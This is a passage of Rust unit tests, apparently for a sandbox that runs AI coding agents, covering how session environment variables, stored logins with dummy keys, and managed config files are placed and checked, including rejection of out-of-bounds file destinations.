    assert!(mount.scratch.is_some(), "OpenCode gets a copy");
    assert_eq!(
        mount.env,
        [
            ("XDG_DATA_HOME".to_owned(), DEPOT_CONFIG_DST.to_owned()),
            ("OPENCODE_DISABLE_AUTOUPDATE".to_owned(), "true".to_owned()),
        ]
    );
    let mut ctx = session(&["opencode"], plan.session.clone());
    // What the OpenCode adapter puts into the session's environment
    // (`super::super::opencode`, `env`).
    ctx.session_env = vec![
        ("HOME".to_owned(), "/home/agent".to_owned()),
        (
            "XDG_DATA_HOME".to_owned(),
            "/home/agent/.local/share".to_owned(),
        ),
        (
            "XDG_CONFIG_HOME".to_owned(),
            "/home/agent/.config".to_owned(),
        ),
        (
            "OPENCODE_CONFIG".to_owned(),
            super::super::opencode::CONFIG_DST.to_owned(),
        ),
        ("OPENCODE_DISABLE_AUTOUPDATE".to_owned(), "true".to_owned()),
    ];
    let env: std::collections::BTreeMap<String, String> =
        profile().effective_env(&ctx, None).into_iter().collect();
    assert_eq!(env["XDG_DATA_HOME"], DEPOT_CONFIG_DST);
    assert_eq!(env["XDG_CONFIG_HOME"], "/home/agent/.config");
    assert_eq!(env["OPENCODE_CONFIG"], super::super::opencode::CONFIG_DST);
    assert_eq!(env["HOME"], "/home/agent");
    assert!(
        env["PATH"].starts_with("/run/humanitl/agent:"),
        "{}",
        env["PATH"]
    );
}

/// GitHub #266: a session of `OpenCode` 2 from the depot is planned like one
/// of `OpenCode` 1: the mount names version 2.6.4 and its program, the copy
/// is the session's `XDG_DATA_HOME`, and it holds the stored `auth.json`,
/// which the fresh database of `OpenCode` 2 imports at its first start.
///
/// Mutation proof: a scratch copy without the credential file
/// (`scratch::create` that skips it) turns the assert on `auth.json` red.
#[test]
fn opencode_2_from_the_depot_is_planned_with_its_version_and_login() {
    let fx = Fixture::new();
    let depot =
        super::store::tests::filled_version(&fx.paths.data_dir(), "opencode", "opencode", "2.6.4");
    let login = r#"{"opencode":{"type":"api","key":"sk-zen-0123"}}"#;
    {
        use std::os::unix::fs::PermissionsExt as _;
        let stored = depot.credentials_dir().join("auth.json");
        std::fs::write(&stored, login).unwrap();
        std::fs::set_permissions(&stored, std::fs::Permissions::from_mode(0o600)).unwrap();
    }
    let command = vec![OsString::from("opencode")];
    let plan = plan_session(&DepotInput {
        config: &depot_for("opencode"),
        lock: &SourceLock::none(),
        paths: &fx.paths,
        session: SessionId::nil(),
        adapter: "opencode",
        command: &command,
        from_caller: false,
        purpose: Purpose::Start,
        programs: None,
        keys: None,
    })
    .unwrap();
    let mount = plan.session.mount.clone().expect("mounted");
    assert_eq!(mount.version, "2.6.4");
    assert!(
        mount.program_dir.ends_with("program/2.6.4"),
        "{}",
        mount.program_dir.display()
    );
    assert_eq!(
        mount.program_dst(),
        Path::new("/run/humanitl/agent/opencode")
    );
    assert!(
        mount
            .env
            .contains(&("XDG_DATA_HOME".to_owned(), DEPOT_CONFIG_DST.to_owned()))
    );
    let copy = mount.scratch.expect("OpenCode gets a copy");
    assert_eq!(
        std::fs::read_to_string(copy.join("opencode/auth.json")).unwrap(),
        login
    );
}

/// GitHub #304: a start reads the names of the stored logins once, from the
/// fresh copy, without a key. What the agent writes into the copy later
/// reaches no plan, neither the running one nor a preview of the same
/// session. A login that cannot be read is a warning that quotes nothing.
///
/// Mutation proofs: names read from the copy in a preview too, or a silent
/// failure, turn this red.
#[test]
fn the_names_of_stored_logins_are_read_once_at_the_start() {
    use std::os::unix::fs::PermissionsExt as _;
    let fx = Fixture::new();
    let depot = filled(&fx.paths.data_dir(), "opencode", "opencode");
    let stored = depot.credentials_dir().join("auth.json");
    let store = |text: &str| {
        std::fs::write(&stored, text).unwrap();
        std::fs::set_permissions(&stored, std::fs::Permissions::from_mode(0o600)).unwrap();
    };
    let login = |name: &str| format!(r#""{name}":{{"type":"api","key":"sk-persons-secret"}}"#);
    let command = vec![OsString::from("opencode")];
    let config = depot_for("opencode");
    let plan = |purpose| {
        plan_session(&DepotInput {
            config: &config,
            lock: &SourceLock::none(),
            paths: &fx.paths,
            session: SessionId::nil(),
            adapter: "opencode",
            command: &command,
            from_caller: false,
            purpose,
            keys: None,
            programs: None,
        })
        .unwrap()
    };
    let none = plan(Purpose::Start);
    assert!(none.session.stored_logins.is_empty());
    assert!(none.warnings.is_empty(), "no login is no finding");
    drop(none);

    store(&format!("{{{},{}}}", login("openai"), login("xai")));
    let started = plan(Purpose::Start);
    assert_eq!(started.session.stored_logins, ["openai", "xai"]);
    assert!(started.warnings.is_empty(), "{:?}", started.warnings);
    let copy = started.session.mount.clone().unwrap().scratch.unwrap();
    std::fs::write(
        copy.join("opencode/auth.json"),
        format!("{{{}}}", login("by-the-agent")),
    )
    .unwrap();
    let preview = plan(Purpose::Preview);
    assert_eq!(preview.session.mount, started.session.mount);
    assert!(preview.session.stored_logins.is_empty());
    assert!(preview.warnings.is_empty());
    drop(started);

    let many: Vec<String> = (0..65).map(|n| login(&format!("p{n}"))).collect();
    let large = format!("{{{}}}{}", login("openai"), " ".repeat(64 * 1024));
    let unknown = r#"{"sk-persons-secret":{"type":"other"}}"#;
    for text in [
        "sk-persons-secret",
        unknown,
        &large,
        &format!("{{{}}}", many.join(",")),
    ] {
        store(text);
        let plan = plan(Purpose::Start);
        assert!(plan.session.stored_logins.is_empty());
        let [found] = plan.warnings.as_slice() else {
            panic!("one warning, not {:?}", plan.warnings);
        };
        assert_eq!((found.code, found.severity), (AGENT_013, Severity::Warning));
        assert!(!format!("{found:?}").contains("sk-persons"), "{found:?}");
        // Too large to read is not known to be damaged.
        assert_eq!(found.fix.is_none(), text.len() > 64 * 1024, "{found:?}");
    }
}

/// Where each agent reads what Humanitl manages, by the variables of the
/// session (`$NAME` is replaced by its value), from the sources its adapter's
/// module documentation names. `agy` reads its settings through the adapter's
/// launcher, which copies the seed.
const READ_PLACES: &[(&str, &[&str])] = &[
    (
        "opencode",
        &[
            "$XDG_CONFIG_HOME/opencode",
            "/etc/opencode",
            "$OPENCODE_CONFIG",
            "$OPENCODE_MODELS_PATH",
        ],
    ),
    ("pi", &["$PI_CODING_AGENT_DIR"]),
    ("claude", &["$CLAUDE_CONFIG_DIR", "/etc/claude-code"]),
    (
        "codex",
        &["$CODEX_HOME", "/etc/codex", "$HOME/.agents/skills"],
    ),
    ("agy", &["$HOME/.gemini", "/etc/humanitl/agy/settings.json"]),
];

/// GitHub #303: for every agent and both sources, each managed file lies
/// where the agent reads it in that session, the backends accept it there,
/// and none takes the place of the sign-in.
///
/// Mutation proof: `adapter_files` that moves nothing turns the isolated case
/// of Codex red.
#[test]
fn managed_files_lie_where_the_agent_reads_them_from_both_sources() {
    use crate::agent::{AdapterRegistry, AgentContext, AgentKey};
    let registry = AdapterRegistry::builtin();
    let mut checked = 0;
    for agent in known_agents() {
        let places = READ_PLACES
            .iter()
            .find(|(id, _)| *id == agent.id)
            .unwrap_or_else(|| panic!("{}: add where it reads its files", agent.id))
            .1;
        let adapter = registry.get(agent.id).unwrap();
        let llm = humanitl_config::LlmConfig {
            endpoint: Some("http://10.0.0.5:4000/v1".parse().unwrap()),
            models: vec!["qwen3-coder".to_owned()],
            ..humanitl_config::LlmConfig::default()
        };
        let ctx = AgentContext::new(SessionId::nil(), PathBuf::from("/p"), llm)
            .with_llm_key(AgentKey::Withheld);
        for (config, isolated) in [(Config::default(), false), (depot_for(agent.id), true)] {
            let fx = Fixture::new();
            filled(&fx.paths.data_dir(), agent.id, agent.program);
            let plan = plan_session(&DepotInput {
                config: &config,
                lock: &SourceLock::none(),
                paths: &fx.paths,
                session: SessionId::nil(),
                adapter: agent.id,
                command: &adapter.command(&ctx),
                from_caller: false,
                purpose: Purpose::Preview,
                keys: None,
                programs: None,
            })
            .unwrap();
            assert_eq!(plan.session.mount.is_some(), isolated, "{}", agent.id);
            let mut session = session(&[agent.program], plan.session);
            session.session_env = adapter.env(&ctx);
            session.files = (session.agent_depot)
                .adapter_files(adapter, &ctx, &mut Vec::new())
                .unwrap();
            crate::BwrapBackend::check_agent_files(&session).unwrap();
            let env: std::collections::BTreeMap<String, String> = profile()
                .effective_env(&session, None)
                .into_iter()
                .collect();
            let read: Vec<PathBuf> = places
                .iter()
                .map(|place| match place.strip_prefix('$') {
                    None => PathBuf::from(place),
                    Some(rest) => {
                        let (name, below) = rest.split_once('/').unwrap_or((rest, ""));
                        Path::new(&env[name])
                            .components()
                            .chain(Path::new(below).components())
                            .collect()
                    }
                })
                .collect();
            let managed: Vec<&Path> = session
                .files
                .iter()
                .filter(|file| !file.secret)
                .map(|file| file.dst.as_path())
                .collect();
            assert!(!managed.is_empty(), "{}", agent.id);
            for dst in managed {
                // The adapter's own copy under /etc/humanitl is named by a
                // variable or read by its launcher; the table says which.
                assert!(
                    read.iter().any(|place| dst.starts_with(place)),
                    "{} (isolated: {isolated}) does not read {}; it reads {read:?}",
                    agent.id,
                    dst.display()
                );
                if let Some(file) = agent.recipe.and_then(|recipe| recipe.credential_file) {
                    assert_ne!(dst, Path::new(DEPOT_CONFIG_DST).join(file), "{}", agent.id);
                }
            }
            checked += 1;
        }
    }
    assert_eq!(checked, READ_PLACES.len() * 2, "every agent, both sources");
}

/// GitHub #303: only files of the configuration directory move into the
/// copy, and the place under `/run/humanitl` stays closed to an adapter's
/// file otherwise: outside the copy, on the copy itself, and in a session
/// without one. Mutation proof: `in_copy` that ignores the mount, or takes
/// all of `/run/humanitl`, turns this red.
#[test]
fn only_the_inside_of_the_copy_is_open_to_managed_files() {
    use crate::agent::SandboxFile;
    let fx = Fixture::new().with_claude();
    let plan = fx
        .plan(
            &depot_for("claude"),
            &SourceLock::none(),
            &["claude"],
            false,
        )
        .unwrap();
    let env = vec![(
        "CLAUDE_CONFIG_DIR".to_owned(),
        "/home/agent/.claude".to_owned(),
    )];
    let managed = Some("CLAUDE_CONFIG_DIR");
    assert_eq!(
        plan.session.moved_dir(managed, &env).as_deref(),
        Some(Path::new("/home/agent/.claude"))
    );
    assert_eq!(plan.session.moved_dir(None, &env), None);
    assert_eq!(plan.session.moved_dir(Some("HOME"), &env), None);
    assert_eq!(DepotSession::default().moved_dir(managed, &env), None);

    let accepted = |depot: &DepotSession, dst: &str| {
        let mut session = session(&["claude"], depot.clone());
        session.files = vec![SandboxFile::read_only(dst, "x")];
        crate::BwrapBackend::check_agent_files(&session).is_ok()
    };
    let inside = "/run/humanitl/agent-config/x";
    assert!(accepted(&plan.session, inside));
    assert!(!accepted(&DepotSession::default(), inside), "no copy");
    for dst in [
        DEPOT_CONFIG_DST,
        "/run/humanitl/agent-config/../proxy.sock",
        "/run/humanitl/agent/claude",
        "/run/humanitl/x",
    ] {
        assert!(!accepted(&plan.session, dst), "{dst}");
    }
}

/// GitHub #303: only files of the variable the recipe moves go into the copy.
/// `OpenCode`'s recipe moves `XDG_DATA_HOME`, its managed files lie under
/// `XDG_CONFIG_HOME`; with both on one directory they stay where that
/// variable, which the depot leaves alone, still points.
///
/// Mutation proof: `managed_dir_env` that answers the recipe's variable for
/// every adapter turns this red.
#[test]
fn files_of_another_variable_stay_when_both_name_one_directory() {
    use crate::agent::{AdapterRegistry, AgentContext};
    let registry = AdapterRegistry::builtin();
    let adapter = registry.get("opencode").unwrap();
    let shared = "/home/agent/.local/share";
    let ctx = AgentContext::new(
        SessionId::nil(),
        PathBuf::from("/p"),
        humanitl_config::LlmConfig::default(),
    )
    .with_config_home(Some(PathBuf::from(shared)));
    let env = adapter.env(&ctx);
    for key in ["XDG_CONFIG_HOME", "XDG_DATA_HOME"] {
        assert!(
            env.contains(&(key.to_owned(), shared.to_owned())),
            "{env:?}"
        );
    }
    let fx = Fixture::new();
    filled(&fx.paths.data_dir(), "opencode", "opencode");
    let plan = fx
        .plan(
            &depot_for("opencode"),
            &SourceLock::none(),
            &["opencode"],
            false,
        )
        .unwrap();
    assert!(plan.session.mount.is_some());
    let files = plan
        .session
        .adapter_files(adapter, &ctx, &mut Vec::new())
        .unwrap();
    assert!(files.iter().any(|file| file.dst.starts_with(shared)));
    assert!(
        !files
            .iter()
            .any(|file| file.dst.starts_with(DEPOT_CONFIG_DST))
    );
}

/// GitHub #303: a stored file that cannot be used stops the agent, by its own
/// command and by its bare name from the caller; a shell of the caller starts
/// without the stored content and gets the finding as a warning.
///
/// Mutation proof: `beside_a_shell` that always answers `false` turns this
/// red.
#[test]
fn a_broken_stored_file_is_a_warning_beside_a_shell_and_stops_the_agent() {
    use crate::agent::{AdapterRegistry, AgentContext};
    let registry = AdapterRegistry::builtin();
    let adapter = registry.get("codex").unwrap();
    let fx = Fixture::new();
    let depot = filled(&fx.paths.data_dir(), "codex", "codex");
    let broken = depot.config_dir().join("config.toml");
    std::fs::write(&broken, "own = [").unwrap();
    std::fs::set_permissions(&broken, std::os::unix::fs::PermissionsExt::from_mode(0o600)).unwrap();
    let plan = fx
        .plan(&depot_for("codex"), &SourceLock::none(), &["codex"], false)
        .unwrap();
    let ctx = AgentContext::new(
        SessionId::nil(),
        PathBuf::from("/p"),
        humanitl_config::LlmConfig::default(),
    );
    let mut warnings = Vec::new();
    let mut files = |ctx: &AgentContext| plan.session.adapter_files(adapter, ctx, &mut warnings);
    let called = |word: &str| ctx.clone().with_command_from_caller(vec![word.into()]);
    for ctx in [&ctx, &called("codex")] {
        let found = files(ctx).unwrap_err();
        assert_eq!(found.code, AGENT_013);
        assert_eq!(found.severity, Severity::Blocking);
    }
    let laid = files(&called("bash")).unwrap();
    let [warning] = warnings.as_slice() else {
        panic!("one finding, not {warnings:?}");
    };
    assert_eq!(warning.code, AGENT_013);
    assert_eq!(warning.severity, Severity::Warning);
    let place = Path::new(DEPOT_CONFIG_DST).join("config.toml");
    let managed = laid.iter().find(|file| file.dst == place).unwrap();
    assert!(!managed.secret, "nothing of the person's is in it");
}
